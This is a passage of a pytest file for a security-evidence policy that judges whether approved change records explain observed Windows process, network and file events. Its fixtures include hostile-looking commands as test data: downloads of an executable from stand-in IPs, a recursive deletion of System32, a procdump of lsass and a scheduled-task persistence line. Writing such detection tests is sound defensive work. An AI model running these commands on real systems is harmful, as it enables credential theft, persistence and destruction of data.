"""Executable tests for CTX-1.5 (frozen spec: docs/experiment_design_qwen_roles.md §5.2, revision 4.5).

Each test names the §5.2 clause, decision-table row (§5.10) or consistency-matrix rule (§5.12) whose CTX-level fact it checks.
Verdicts, compromise and triage belong to the not-yet-implemented AGG / COMP / TRIAGE policies; these tests assert the context
results, dimensions, coverage, explanation scope, TI tiers and vendor-list results those policies will consume.
"""
from __future__ import annotations

import base64
import hashlib
import json
import random
from datetime import datetime, timedelta, timezone
from pathlib import Path

import pytest

from aegis.evaluation.evidence_policy import ctx
from aegis.evaluation.evidence_policy.ctx import (AdmissibleSignature, analyze_context, assess_vendor_list, executed_content,
                                                   process_provenance, vendor_list_mitigates)
from aegis.evaluation.evidence_policy.prov import SEC, SYSMON, analyze_provenance
from aegis.security.schemas import NormalizedEvent

ROOT = Path(__file__).resolve().parents[2]
UTC = timezone.utc
T0 = datetime(2026, 3, 16, 9, 14, 0, tzinfo=UTC)
PS = r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"
CCM = r"C:\Windows\CCM\CcmExec.exe"
SYSTEM = "NT AUTHORITY\\SYSTEM"
SYSOP = "Microsoft-Windows-Sysmon/Operational"
SCRIPT = "Get-CimInstance Win32_Product | Select-Object Name,Version"
DROP = object()


def sha(s: str) -> str:
    return hashlib.sha256(s.encode("utf-8")).hexdigest()


def b64ps(s: str) -> str:
    return base64.b64encode(s.encode("utf-16-le")).decode()


def enc(script: str) -> str:
    return "powershell.exe -NoProfile -ExecutionPolicy Bypass -EncodedCommand " + b64ps(script)


def t(sec: float) -> datetime:
    return T0 + timedelta(seconds=sec)


def ev(uid, ts, **kw) -> NormalizedEvent:
    return NormalizedEvent(event_uid=f"c:{uid}", dataset="c", record_ref=f"c.jsonl#{uid}", timestamp=ts, **kw)


def _apply(md: dict, over: dict) -> dict:
    md = dict(md)
    for k, v in over.items():
        if v is DROP:
            md.pop(k, None)
        else:
            md[k] = v
    return md


def action(**over) -> dict:
    return _apply({"action_type": "script_execution", "configmgr_script_name": "Inventory-InstalledProducts",
                   "approved_content_ref": "CHG-1/ATT-1", "content_sha256_derived": sha(SCRIPT),
                   "approved_destinations": [], "approved_paths": []}, over)


def change(uid="chg", provider="ITSM", **over) -> NormalizedEvent:
    md = _apply({"change_id": "CHG-1", "status": "approved", "window_start": "2026-03-16T08:00:00Z",
                 "window_end": "2026-03-16T12:00:00Z", "scope_hosts": ["adm05"], "scope_principals": [SYSTEM],
                 "mechanism": "ConfigMgr Run Scripts", "mechanism_images": ["ccmexec.exe"], "approved_actions": [action()]}, over)
    return ev(uid, T0 - timedelta(days=1), provider=provider, category="change_record", metadata=md)


def content(uid="att", text=SCRIPT, **over) -> NormalizedEvent:
    md = _apply({"attachment_id": "CHG-1/ATT-1", "attached_to_change": "CHG-1", "script_text": text,
                 "script_text_sha256_derived": sha(text)}, over)
    return ev(uid, T0 - timedelta(days=1), provider="ITSM attachment", category="approved_script_content", metadata=md)


def approval(uid="apr", name="Inventory-InstalledProducts", state="Approved", author="CORP\\jdoe", approver="CORP\\asmith", **extra):
    return ev(uid, T0 - timedelta(days=1), provider="ConfigMgr console", category="configmgr_script_approval",
              metadata={"script_name": name, "approval_state": state, "author": author, "approver": approver, **extra})


def status_rec(uid="st", name="Inventory-InstalledProducts", ts=None):
    return ev(uid, ts or t(60), hostname="adm05", provider="ConfigMgr status", category="configmgr_script_status",
              metadata={"client_operation_id": 16777321, "device": "adm05", "script_name": name, "exit_code": 0})


def proc(uid="p", ts=T0, pid=7120, image=PS, parent=CCM, user=SYSTEM, cmd=DROP, guid="{a}", host="adm05", provider=SYSMON,
         ppid=2304, **md):
    cmd = enc(SCRIPT) if cmd is DROP else cmd
    meta = {"EventRecordID": abs(hash(uid)) % 10**6, **({"ProcessGuid": guid} if guid else {}), **md}
    return ev(uid, ts, event_id=1, hostname=host, username=user, process_id=pid, process_name=image, parent_process=parent,
              parent_process_id=ppid, command_line=cmd, provider=provider, channel=SYSOP, category="process_creation", metadata=meta)


def net(uid, ts, guid, dst, pid=7120, image=PS, port=443, host="adm05", src="10.20.0.9"):
    return ev(uid, ts, event_id=3, hostname=host, process_id=pid, process_name=image, source_ip=src, dest_ip=dst, dest_port=port,
              provider=SYSMON, channel=SYSOP, category="network_connection",
              metadata={"EventRecordID": abs(hash(uid)) % 10**6, "ProcessGuid": guid})


def write(uid, ts, guid, path, host="adm05"):
    return ev(uid, ts, event_id=11, hostname=host, provider=SYSMON, channel=SYSOP, category="file_creation",
              metadata={"EventRecordID": abs(hash(uid)) % 10**6, "ProcessGuid": guid, "TargetFilename": path})


def access(uid, ts, src_guid, target=r"C:\Windows\System32\lsass.exe", host="adm05"):
    return ev(uid, ts, event_id=10, hostname=host, provider=SYSMON, channel=SYSOP,
              metadata={"EventRecordID": abs(hash(uid)) % 10**6, "SourceProcessGuid": src_guid, "TargetImage": target,
                        "GrantedAccess": "0x1010"})


def task(uid, ts, name, host="adm05"):
    return ev(uid, ts, event_id=4698, hostname=host, provider=SEC, channel="Security", category="scheduled_task_creation",
              metadata={"EventRecordID": abs(hash(uid)) % 10**6, "TaskName": name})


def proxy(uid, ts, dst, url, src="10.20.0.9", status=200, nbytes=90112):
    return ev(uid, ts, source_ip=src, dest_ip=dst, dest_port=443, provider="WebProxy", category="proxy_http",
              metadata={"source_record_id": f"pxy-{uid}", "method": "GET", "url": url, "status": status, "bytes_received": nbytes})


def sysmon29(uid, ts, guid, path, hexhash, host="adm05"):
    return ev(uid, ts, event_id=29, hostname=host, provider=SYSMON, channel=SYSOP, category="file_executable",
              metadata={"EventRecordID": abs(hash(uid)) % 10**6, "ProcessGuid": guid, "TargetFilename": path,
                        "Hashes": "SHA256=" + hexhash.upper()})


def ti(uid, indicator, matched_event, **over):
    md = _apply({"feed": "vetted-feed", "indicator": indicator, "indicator_type": "ipv4", "match_type": "exact",
                 "matched_on": "observed_connection", "matched_event": matched_event, "first_seen": "2026-03-01",
                 "first_seen_kind": "original_observation", "first_seen_ref": "vendor report 9912 (original sighting)",
                 "last_seen": "2026-03-10", "confidence": "high", "source_reliability": "vetted_commercial",
                 "shared_infrastructure": False, "finding_basis": "external_report"}, over)
    return ev(uid, T0 + timedelta(hours=1), provider="ThreatIntel", category="threat_intel_match", metadata=md)


def vlist(uid="vl", **over):
    md = _apply({"publisher": "BackupVendor Ltd", "process": "bvagent.exe", "list_version": "2026-03-01", "covers_versions": ["9.4"],
                 "endpoints": ["203.0.113.40"], "source": "vendor_official", "retrieved_at": "2026-03-05T10:00:00Z",
                 "document_sha256": sha("vendor list document")}, over)
    return ev(uid, datetime(2026, 3, 1, tzinfo=UTC), provider="VendorDocs", category="endpoint_reference", metadata=md)


def gap(uid, host="ws31", start="2026-03-16T00:00:00Z", end="2026-03-17T00:00:00Z", missing=("network", "file")):
    md = {"missing": list(missing), "gap_start": start, "gap_end": end}
    return ev(uid, T0, hostname=host, provider="AEGIS-collector", category="telemetry_gap",
              metadata={k: v for k, v in md.items() if v is not None})


def inventory(uid, host="ws31", start="2026-03-16T00:00:00Z", end="2026-03-17T00:00:00Z",
              present=("process_creation_command_line", "network", "file")):
    md = {"present": list(present), "inventory_start": start, "inventory_end": end}
    return ev(uid, T0, hostname=host, provider="AEGIS-collector", category="telemetry_inventory",
              metadata={k: v for k, v in md.items() if v is not None})


def run(evs, **kw):
    res = analyze_provenance(evs)
    return res, analyze_context(res, **kw)


def start_cov(res, c, puid="p", chg="c:chg"):
    bi = next(b for b in res.bis_of(f"c:{puid}") if b.kind == "process_start")
    return next(x for x in c.coverage if x.bi_id == bi.bi_id and x.context_uid == chg)


def bi_of(res, uid, kind):
    return next(b for b in res.bis_of(f"c:{uid}") if b.kind == kind)


def derived(c, bi):
    return next(d for d in c.derived if d.bi_id == bi.bi_id)


BASE = lambda: [change(), content(), approval(), status_rec(), proc()]           # noqa: E731  row 6a / draft 2 shape


# =========================================================================== spec binding
def test_spec_hash_matches_frozen_manifest():
    m = json.loads((ROOT / "evaluation/freeze/freeze_manifest_rev4_5.json").read_text(encoding="utf-8"))
    assert ctx.FROZEN_SPEC_SHA256 == m["policy_specifications"]["CTX-1.5"]["spec_sha256"] and ctx.POLICY_ID == "CTX-1.5"


def test_context_kinds_are_exactly_the_frozen_list():
    assert set(ctx.CONTEXT_KINDS) == {"change_record", "approved_script_content", "threat_intel_match", "telemetry_gap",
                                      "telemetry_inventory", "endpoint_reference", "configmgr_script_approval",
                                      "configmgr_script_status", "agent_activity_log"}
    res, c = run([proc(), ev("x", T0, provider="Sandbox", category="payload_analysis", metadata={"verdict": "benign"})])
    assert "c:x" not in c.context_records                       # excluded kinds (§15) are never evidence sources


# =========================================================================== frozen drafts v7 (read-only cross-check)
DRAFTS = json.loads((ROOT / "evaluation/scenarios/drafts_for_review/qwen_roles_drafts_v7.json").read_text(encoding="utf-8"))


def _draft(i):
    s = DRAFTS["scenarios"][i]
    res = analyze_provenance([NormalizedEvent.model_validate(e) for e in s["events"]])
    return s, res, analyze_context(res)


@pytest.mark.parametrize("i", [1, 3, 4])
def test_drafts_context_results_equal_the_frozen_applicability(i):
    """D2 FULL (CTX-EXPL), D4 UNRELATED + NOT_COVERING (TI-U3), D5 PARTIAL (CTX-PART): every frozen result and dimension."""
    s, res, c = _draft(i)
    for a in s["context_applicability"]:
        rec_uid = next(cr["event_uids"][0] for cr in s["context_records"] if cr["record"] == a["record"])
        if c.context_records[rec_uid] == "endpoint_reference":
            got = next(v for v in c.vendor_lists if v.record_uid == rec_uid and v.network_record_uid == a["applies_to"])
            dims = got.dimensions
        else:
            bi = next(b for b in res.bis_of(a["applies_to"]) if b.kind == "process_start")
            got = next(x for x in c.coverage if x.bi_id == bi.bi_id and x.context_uid == rec_uid)
            dims = {**got.dimensions, **({"product_approval_corroborating": got.corroboration["product_approval"],
                                          "same_name_approval_records": got.corroboration["same_name_approval_records"]}
                                         if got.corroboration else {})}
        assert got.result == a["result"]
        for k, v in a["dimensions"].items():
            if k == "operation_record_corroborating":
                assert got.corroboration["operation_status"] == v
            else:
                assert dims[k] == v, (k, dims[k], v)


def test_draft3_gap_overlaps_its_process_and_draft4_ti_is_unverified_medium():
    _, res, c = _draft(2)
    p = next(r for r in res.records.values() if r.category == "process_creation")
    assert c.gap_overlaps(p.hostname, p.timestamp) == ["v7draft03_ps_insufficient:2"]            # TRI-VIS (D3)
    _, _, c4 = _draft(3)
    assert [(a.tier, a.grade) for a in c4.ti] == [("medium", "unverified")]                     # TI-U3 (D4)


# =========================================================================== §5.2.2 change record x process start
def test_full_requires_every_dimension_and_is_legitimate_authorisation():
    """Row 6a / CTX-EXPL: content-linked ConfigMgr script (assumptions A1-A3)."""
    res, c = run(BASE())
    cv = start_cov(res, c)
    assert cv.result == "FULL" and cv.effect == "legitimate_authorisation"
    assert set(cv.dimensions.values()) == {"match"} and set(cv.dimensions) >= set(ctx.REQUIRED_PROCESS_DIMENSIONS)
    assert cv.corroboration["product_approval"] == "name_consistent_not_exact"
    assert cv.corroboration["operation_status"] == "recorded_name_only_not_linkable"
    assert c.full_covered(bi_of(res, "p", "process_start").process_key)


@pytest.mark.parametrize("case,result,dim", [
    ("wrong_host", "UNRELATED", ("host", "mismatch")),
    ("before_window", "UNRELATED", ("time", "mismatch")),
    ("after_window", "UNRELATED", ("time", "mismatch")),
    ("wrong_mechanism", "UNRELATED", ("mechanism", "mismatch")),
    ("wrong_principal", "CONTRADICTED", ("principal", "mismatch")),
    ("wrong_content", "CONTRADICTED", ("action", "mismatch")),
    ("not_approved", "NOT_APPROVED", ("status", "mismatch")),
    ("same_provider", "PARTIAL", ("independent_telemetry", "not_observable")),
    ("principal_undeclared", "PARTIAL", ("principal", "undeclared")),
    ("mechanism_undeclared", "PARTIAL", ("mechanism", "undeclared")),
    ("actions_undeclared", "PARTIAL", ("action", "undeclared")),
    ("actions_empty", "PARTIAL", ("action", "undeclared")),
    ("content_not_observable", "PARTIAL", ("action", "not_observable")),        # row 6d / CTX-CM
    ("truncated_payload", "PARTIAL", ("action", "not_observable")),
    ("name_only", "DEFECTIVE", ("action", "defective")),                        # row 6c / CTX-CM
    ("content_missing", "DEFECTIVE", ("action", "defective")),
    ("content_hash_not_reproducible", "DEFECTIVE", ("action", "defective")),
    ("content_text_tampered", "DEFECTIVE", ("action", "defective")),             # declared hashes agree, text does not
    ("action_hash_differs", "DEFECTIVE", ("action", "defective")),
    ("content_other_change", "DEFECTIVE", ("action", "defective")),
])
def test_each_dimension_failure_gives_its_frozen_result(case, result, dim):
    evs = {e.event_uid: e for e in BASE()}
    if case == "wrong_host":
        evs["c:p"] = proc(host="adm06")
    elif case == "before_window":
        evs["c:p"] = proc(ts=datetime(2026, 3, 16, 7, 59, 59, tzinfo=UTC))
    elif case == "after_window":
        evs["c:p"] = proc(ts=datetime(2026, 3, 16, 12, 0, 1, tzinfo=UTC))
    elif case == "wrong_mechanism":
        evs["c:p"] = proc(parent=r"C:\Windows\explorer.exe")
    elif case == "wrong_principal":
        evs["c:p"] = proc(user="CORP\\mallory")
    elif case == "wrong_content":
        evs["c:p"] = proc(cmd=enc(SCRIPT + "; Invoke-WebRequest http://198.51.100.9/x"))
    elif case == "not_approved":
        evs["c:chg"] = change(status="pending")
    elif case == "same_provider":
        evs["c:chg"] = change(provider=SYSMON)
    elif case == "principal_undeclared":
        evs["c:chg"] = change(scope_principals=DROP)
    elif case == "mechanism_undeclared":
        evs["c:chg"] = change(mechanism_images=DROP)
    elif case == "actions_undeclared":
        evs["c:chg"] = change(approved_actions=DROP)
    elif case == "actions_empty":
        evs["c:chg"] = change(approved_actions=[])
    elif case == "content_not_observable":
        evs["c:p"] = proc(cmd=r"powershell.exe -ExecutionPolicy Bypass -File C:\Windows\CCM\Scripts\inv.ps1")
    elif case == "truncated_payload":
        evs["c:p"] = proc(cmd=enc(SCRIPT)[:-3])
    elif case == "name_only":
        evs["c:chg"] = change(approved_actions=[action(approved_content_ref=DROP, content_sha256_derived=DROP)])
    elif case == "content_missing":
        del evs["c:att"]
    elif case == "content_hash_not_reproducible":
        evs["c:att"] = content(script_text_sha256_derived=sha("something else"))
    elif case == "content_text_tampered":
        evs["c:att"] = content(script_text=r"Remove-Item C:\Windows\System32 -Recurse", script_text_sha256_derived=sha(SCRIPT))
    elif case == "action_hash_differs":
        evs["c:chg"] = change(approved_actions=[action(content_sha256_derived=sha("other"))])
    elif case == "content_other_change":
        evs["c:att"] = content(attached_to_change="CHG-9")
    res, c = run(list(evs.values()))
    cv = start_cov(res, c)
    assert cv.result == result and cv.dimensions[dim[0]] == dim[1]
    assert cv.effect == ctx.EFFECT[result]
    assert not c.full_covered(cv.process_key)                     # nothing but FULL is legitimate-authorisation evidence


def test_contradicted_carries_rf7_on_the_root_and_undeclared_is_never_a_wildcard():
    res, c = run([*BASE()[:-1], proc(user="CORP\\mallory")])
    assert c.rf7_roots() == [f"PI:{bi_of(res, 'p', 'process_start').process_key}"]
    for wildcard in (["*"], ["adm*"], ["ADM05.corp.example"], [".*"]):
        res, c = run([change(scope_hosts=wildcard), *BASE()[1:]])
        assert start_cov(res, c).result == "UNRELATED"            # no wildcard, prefix, FQDN or pattern matching


def test_window_bounds_are_inclusive_and_names_case_insensitive():
    for ts in (datetime(2026, 3, 16, 8, 0, tzinfo=UTC), datetime(2026, 3, 16, 12, 0, tzinfo=UTC)):
        res, c = run([*BASE()[:-1], proc(ts=ts)])
        assert start_cov(res, c).result == "FULL"
    res, c = run([change(scope_hosts=["ADM05"], scope_principals=["nt authority\\system"]), *BASE()[1:]])
    assert start_cov(res, c).result == "FULL"


@pytest.mark.parametrize("over,why", [
    ({"window_start": DROP}, "missing required field: window_start"),
    ({"status": DROP}, "missing required field: status"),
    ({"window_end": "2026-03-16T12:00:00"}, "unparsable window"),
    ({"window_end": "2026-03-16T07:00:00Z"}, "window_end before window_start"),
    ({"scope_hosts": "adm05"}, "scope_hosts is not a list"),
    ({"approved_actions": "run the script"}, "approved_actions is not a list"),
])
def test_missing_or_unparsable_required_field_is_defective(over, why):
    """§5.2.2 DEFECTIVE: no benign effect; a context defect (visibility limitation)."""
    res, c = run([change(**over), *BASE()[1:]])
    cv = start_cov(res, c)
    assert cv.result == "DEFECTIVE" and cv.effect == "context_defect" and any(why in r for r in cv.reasons)
    assert any(d.record_uid == "c:chg" for d in c.defects)


def test_row_12b_defective_change_has_no_benign_effect_on_an_s1_access():
    """Row 12b / CTX-DEF: S1 Sysmon 10 access + a DEFECTIVE change record."""
    res, c = run([change(window_end=DROP), proc(cmd=r"C:\Tools\audit.exe -dump"), access("acc", t(5), "{a}")])
    assert start_cov(res, c).result == "DEFECTIVE"
    d = derived(c, bi_of(res, "acc", "process_access"))
    assert not d.covered


def test_row_1a_unrelated_change_has_no_effect():
    res, c = run([change(scope_hosts=["srv99"]), *BASE()[1:], access("acc", t(5), "{a}")])
    assert start_cov(res, c).result == "UNRELATED" and not derived(c, bi_of(res, "acc", "process_access")).covered


def test_command_exact_and_installer_image_actions():
    cmd = r'"C:\Program Files\Vendor\setup.exe" /quiet /norestart'
    a = action(approved_content_ref=DROP, content_sha256_derived=DROP, configmgr_script_name=DROP, command_exact=cmd)
    res, c = run([change(approved_actions=[a]), proc(cmd=cmd)])
    assert start_cov(res, c).result == "FULL"
    res, c = run([change(approved_actions=[a]), proc(cmd=cmd + " ")])
    assert start_cov(res, c).dimensions["action"] == "mismatch"          # exact means exact
    inst = action(approved_content_ref=DROP, content_sha256_derived=DROP, configmgr_script_name=DROP, installer_image="bvsetup.exe")
    res, c = run([change(approved_actions=[inst]), proc(image=r"C:\Temp\BVSetup.exe", cmd="BVSetup.exe /s")])
    assert start_cov(res, c).result == "FULL"
    res, c = run([change(approved_actions=[inst]), proc(image=r"C:\Temp\bvsetup2.exe", cmd="bvsetup2.exe /s")])
    assert start_cov(res, c).result == "CONTRADICTED"


def test_several_actions_best_result_counts():
    other = action(approved_content_ref="CHG-1/ATT-2", content_sha256_derived=sha("x"))      # its content is missing
    res, c = run([change(approved_actions=[other, action()]), *BASE()[1:]])
    assert start_cov(res, c).result == "FULL" and start_cov(res, c).linked_action == 1
    wrong = action(approved_content_ref=DROP, content_sha256_derived=DROP, configmgr_script_name=DROP, command_exact="x")
    res, c = run([change(approved_actions=[other, wrong]), *BASE()[1:]])
    assert start_cov(res, c).result == "DEFECTIVE"                      # defective outranks mismatch (CI-6)


# =========================================================================== §5.2.5 ConfigMgr corroboration
@pytest.mark.parametrize("apr,expected_result,corr", [
    ([], "FULL", "not_observable"),
    ([approval(author="CORP\\jdoe", approver="CORP\\JDOE")], "CONTRADICTED", "mismatch"),       # self-approved
    ([approval(state="Pending")], "CONTRADICTED", "mismatch"),
    ([approval(), approval("apr2")], "FULL", "name_consistent_not_exact"),                       # duplicate names permitted
    ([approval(name="Other-Script")], "FULL", "not_observable"),
])
def test_configmgr_corroboration_by_name_only(apr, expected_result, corr):
    res, c = run([change(), content(), *apr, proc()])
    cv = start_cov(res, c)
    assert cv.result == expected_result and cv.corroboration["product_approval"] == corr


def test_configmgr_records_never_supply_exact_identity():
    """A hash or GUID on a ConfigMgr record (not documented, never asserted) and a status record cannot replace the content link."""
    name_only = action(approved_content_ref=DROP, content_sha256_derived=DROP)
    res, c = run([change(approved_actions=[name_only]), approval(script_hash=sha(SCRIPT), script_guid="{1}"), status_rec(),
                  ev("log", t(30), hostname="adm05", provider="ConfigMgr client Scripts.log", category="agent_activity_log",
                     metadata={"activity": "script run recorded"}), proc()])
    assert start_cov(res, c).result == "DEFECTIVE"
    assert c.context_records["c:log"] == "agent_activity_log"


# =========================================================================== contested, duplicate and PROV-identity interaction
def test_duplicate_context_records_count_once_and_keep_full():
    dup = change().model_copy(update={"event_uid": "c:chg2", "record_ref": "export2.jsonl#1"})
    res, c = run([*BASE(), dup])
    assert res.duplicates.get("c:chg2") == "c:chg" or res.duplicates.get("c:chg") == "c:chg2"
    assert [x.result for x in c.coverage if x.bi_kind == "process_start"] == ["FULL"]


def test_contested_context_records_are_defective():
    # same record_ref, different content: a PROV reference collision (R-9)
    clash = change(scope_principals=["CORP\\other"]).model_copy(update={"event_uid": "c:chg2"})
    res, c = run([*BASE(), clash])
    assert {x.result for x in c.coverage if x.bi_kind == "process_start"} == {"DEFECTIVE"}
    # different record_ref, same change_id, different content: contested business key (CI-2)
    clash2 = change(uid="chg3", window_end="2026-03-16T23:00:00Z")
    res, c = run([*BASE(), clash2])
    assert {x.result for x in c.coverage if x.bi_kind == "process_start"} == {"DEFECTIVE"}
    assert any(f.kind == "context_contested" for f in c.flags)
    # two different attachments under one id: approved content ambiguous
    res, c = run([*BASE(), content("att2", text=SCRIPT + "\n")])
    assert start_cov(res, c).result == "DEFECTIVE"


def test_conflicting_authorisations_keep_both_results_and_flag_them():
    other = change(uid="chg2", change_id="CHG-2", scope_principals=["CORP\\svc_deploy"],
                   approved_actions=[action(approved_content_ref="CHG-2/ATT-1")])
    res, c = run([*BASE(), other, content("att2", attachment_id="CHG-2/ATT-1", attached_to_change="CHG-2")])
    assert start_cov(res, c).result == "FULL" and start_cov(res, c, chg="c:chg2").result == "CONTRADICTED"
    assert any(f.kind == "conflicting_context" for f in c.flags) and c.rf7_roots()
    assert [s.rf7_on_root for s in c.explanation_scopes] == [True]       # RF7 blocks explanation of the root (§5.5)
    res, c = run(BASE())
    assert [s.rf7_on_root for s in c.explanation_scopes] == [False]


def test_unanchored_process_start_cannot_be_full():
    """CI-4: two contradictory creation records share (host, PID, start, image) -> UNANCHORED (PROV IP-8)."""
    a = proc(guid=None, provider=SEC).model_copy(update={"event_id": 4688, "channel": "Security"})
    b = proc("p2", guid=None, provider=SEC, cmd=enc(SCRIPT) + " -x").model_copy(update={"event_id": 4688, "channel": "Security"})
    res, c = run([change(), content(), a, b])
    assert {start_cov(res, c, u).dimensions["process_identity"] for u in ("p", "p2")} == {"not_observable"}
    assert {start_cov(res, c, u).result for u in ("p", "p2")} <= {"PARTIAL", "CONTRADICTED"}
    assert not any(x.result == "FULL" for x in c.coverage)


def test_merged_4688_and_sysmon1_records_form_one_covered_process():
    s1 = proc(ppid=2304)
    s4688 = proc("q", guid=None, provider=SEC, ppid=2304).model_copy(update={"event_id": 4688, "channel": "Security"})
    res, c = run([change(), content(), approval(), s1, s4688])
    assert res.merges == [("c:q", "c:p")]
    assert [x.result for x in c.coverage if x.bi_kind == "process_start"] == ["FULL"]


def test_signature_fields_on_telemetry_are_never_read_and_ppv_is_never_established():
    """§5.2.2 PPV / B-3: a Sysmon 1 record's signature fields establish nothing."""
    res, c = run([change(), content(), proc(Signed="true", Signature="BackupVendor Ltd", SignatureStatus="Valid")])
    pk = bi_of(res, "p", "process_start").process_key
    assert process_provenance(pk, res).established is False


# =========================================================================== side effects and explanation (§5.2.2 rows 2-4, §5.2.4)
DL = "(New-Object Net.WebClient).DownloadFile('http://198.51.100.60/agent.exe','C:\\ProgramData\\Agent\\agent.exe')"
DL_PATH = "C:\\ProgramData\\Agent\\agent.exe"


def dl_scenario(script=DL, **action_over):
    a = action(content_sha256_derived=sha(script), configmgr_script_name=DROP, **action_over)
    return [change(approved_actions=[a]), content(text=script), proc(cmd=enc(script)),
            net("n", t(2), "{a}", "198.51.100.60"), proxy("px", t(3), "198.51.100.60", "http://198.51.100.60/agent.exe"),
            write("w", t(4), "{a}", DL_PATH), sysmon29("h", t(5), "{a}", DL_PATH, sha("agent.exe bytes"))]


def test_rows_8g_and_9i_side_effects_entailed_by_the_approved_content_are_covered():
    res, c = run(dl_scenario())
    assert start_cov(res, c).result == "FULL"
    for uid, kind in (("n", "network_flow"), ("w", "file_write"), ("h", "file_hash")):
        d = derived(c, bi_of(res, uid, kind))
        assert d.covered and any("entailed_by_approved_content" in x for x in d.basis), (kind, d)
    scope = c.explanation_scopes[0]
    assert scope.case3_candidate_bi_ids == [] and len(scope.explained_bi_ids) == 4
    assert scope.exact_command == enc(DL)                       # RF1/RF2 of this exact approved command are covered


def test_listed_destination_and_path_are_covered_but_never_by_prefix():
    script = "Invoke-RestMethod -Uri $env:UPDATE_URL -OutFile $env:TARGET"         # names neither the IP nor the path
    res, c = run(dl_scenario(script, approved_destinations=["198.51.100.60"], approved_paths=[DL_PATH.lower()]))
    assert derived(c, bi_of(res, "n", "network_flow")).basis == ["c:chg:listed_in_approved_destinations"]
    assert derived(c, bi_of(res, "w", "file_write")).basis == ["c:chg:listed_in_approved_paths"]
    res, c = run(dl_scenario(script, approved_destinations=["198.51.100.6"], approved_paths=["C:\\ProgramData\\Agent"]))
    assert not derived(c, bi_of(res, "n", "network_flow")).covered and not derived(c, bi_of(res, "w", "file_write")).covered
    assert len(c.explanation_scopes[0].case3_candidate_bi_ids) == 3                # flow, write and hash are case-3 candidates


def test_side_effects_of_a_partial_process_are_never_covered():
    """CTX-PART (D5 shape): PARTIAL explains nothing."""
    res, c = run([change(approved_actions=DROP), content(), proc(cmd=enc(DL)), net("n", t(2), "{a}", "198.51.100.60")])
    assert start_cov(res, c).result == "PARTIAL"
    assert derived(c, bi_of(res, "n", "network_flow")).reason == "the BI's process is not FULL-covered"
    assert c.explanation_scopes == []


@pytest.mark.parametrize("listed,covered", [
    ([r"C:\Windows\System32\lsass.exe"], True), (["lsass.exe"], True), ([], False), (["lsass"], False), (["notlsass.exe"], False)])
def test_row_1b_access_target_must_be_explicitly_listed(listed, covered):
    """Row 1b / CTX-EXPL: entailment by the approved command is NOT enough for a credential-store access."""
    script = "Invoke-Audit -Target lsass.exe -ReadOnly"
    res, c = run(dl_scenario(script, approved_access_targets=listed)[:3] + [access("acc", t(5), "{a}")])
    assert start_cov(res, c).result == "FULL"
    d = derived(c, bi_of(res, "acc", "process_access"))
    assert d.covered is covered
    if not covered:
        assert d.reason == "access target not explicitly listed in approved_access_targets"


def _example_524(au_guid="{a}", au_pid=7120, unrelated=False):
    """§5.2.4 example: PI-A (FULL) writes u.exe; 10 s later spawns schtasks (PI-B) with a 4698 record of task Updater."""
    evs = [change(), content(), approval()]
    if unrelated:
        evs += [proc("pz", pid=4400, guid="{z}", parent=r"C:\Windows\explorer.exe", cmd=r"C:\Users\Public\dropper.exe")]
        au_guid, au_pid, parent_img = "{z}", 4400, r"C:\Users\Public\dropper.exe"
        evs += [proc()]                                                  # the approved script still runs, unrelated
    else:
        parent_img = PS
        evs += [proc()]
    evs += [write("w", t(5), au_guid, r"C:\Users\Public\u.exe"),
            proc("pb", ts=t(10), pid=8800, image=r"C:\Windows\System32\cmd.exe", parent=parent_img, ppid=au_pid, guid="{b}",
                 cmd=r"cmd.exe /c schtasks /create /tn Updater /tr C:\Users\Public\u.exe /sc onlogon"),
            task("tk", t(11), "\\Updater")]
    return evs


def test_rows_7b_and_ctx_conf_case3_activity_is_attributed_to_the_full_action():
    """Row 7b / CTX-CONF / IND-M7: the write (same PI) and PI-B's start + entailed task BI (descendant) are case-3 candidates;
    AU's own execution is explained (case 2)."""
    res, c = run(_example_524())
    scope = c.explanation_scopes[0]
    au = bi_of(res, "p", "process_start")
    assert scope.au_bi_id == au.bi_id and scope.explained_bi_ids == [au.bi_id]
    expected = {bi_of(res, "w", "file_write").bi_id, bi_of(res, "pb", "process_start").bi_id, bi_of(res, "tk", "service_task").bi_id}
    assert set(scope.case3_candidate_bi_ids) == expected
    assert scope.descendant_process_keys == [bi_of(res, "pb", "process_start").process_key]
    assert scope.logon_session_attribution == "not_evaluated"


def test_row_7c_the_same_activity_from_an_unrelated_process_is_not_attributed():
    """Row 7c / CTX-CONF: unlinked activity is not case 3 of the approved action (AGG: malicious, not conflicting)."""
    res, c = run(_example_524(unrelated=True))
    scope = next(s for s in c.explanation_scopes if s.au_process_key == bi_of(res, "p", "process_start").process_key)
    assert scope.case3_candidate_bi_ids == [] and scope.descendant_process_keys == []


def test_rows_7a_and_12a_bis_on_unrelated_roots_are_outside_the_scope():
    other = [proc("o", pid=5000, guid="{o}", parent=r"C:\Windows\explorer.exe", user="CORP\\bob", cmd=enc("whoami")),
             write("ow", t(20), "{o}", r"C:\Users\Public\x.exe")]
    res, c = run(BASE() + other)
    scope = c.explanation_scopes[0]
    for uid, kind in (("o", "process_start"), ("ow", "file_write")):
        assert bi_of(res, uid, kind).bi_id not in scope.case3_candidate_bi_ids + scope.explained_bi_ids


def test_row_1c_descendant_access_not_listed_is_case3():
    evs = BASE() + [proc("pb", ts=t(10), pid=8800, image=r"C:\Tools\procdump.exe", parent=PS, ppid=7120, guid="{b}",
                         cmd=r"procdump.exe -ma lsass.exe"), access("acc", t(12), "{b}")]
    res, c = run(evs)
    assert bi_of(res, "acc", "process_access").bi_id in c.explanation_scopes[0].case3_candidate_bi_ids


def test_descendant_linkage_needs_a_consistent_parent_and_no_termination():
    pb = lambda parent, ppid=7120: proc("pb", ts=t(10), pid=8800, image=r"C:\Windows\System32\cmd.exe", parent=parent,    # noqa: E731
                                        ppid=ppid, guid="{b}", cmd="cmd.exe /c whoami")
    res, c = run(BASE() + [pb(r"C:\Windows\explorer.exe")])                       # parent image inconsistent with PI-A
    assert c.explanation_scopes[0].descendant_process_keys == []
    res, c = run(BASE() + [pb(PS, ppid=9999)])                                    # parent PID resolves to nothing
    assert c.explanation_scopes[0].descendant_process_keys == []
    term = ev("t5", t(8), event_id=5, hostname="adm05", process_id=7120, process_name=PS, provider=SYSMON, channel=SYSOP,
              metadata={"EventRecordID": 77, "ProcessGuid": "{a}"})
    res, c = run(BASE() + [term, pb(PS)])                                         # PI-A ended before the child started
    assert c.explanation_scopes[0].descendant_process_keys == []


def test_row_14c_approved_text_creating_the_task_covers_the_task_bi():
    script = "Register-ScheduledTask -TaskName InvRefresh -Action (New-ScheduledTaskAction -Execute 'powershell.exe')"
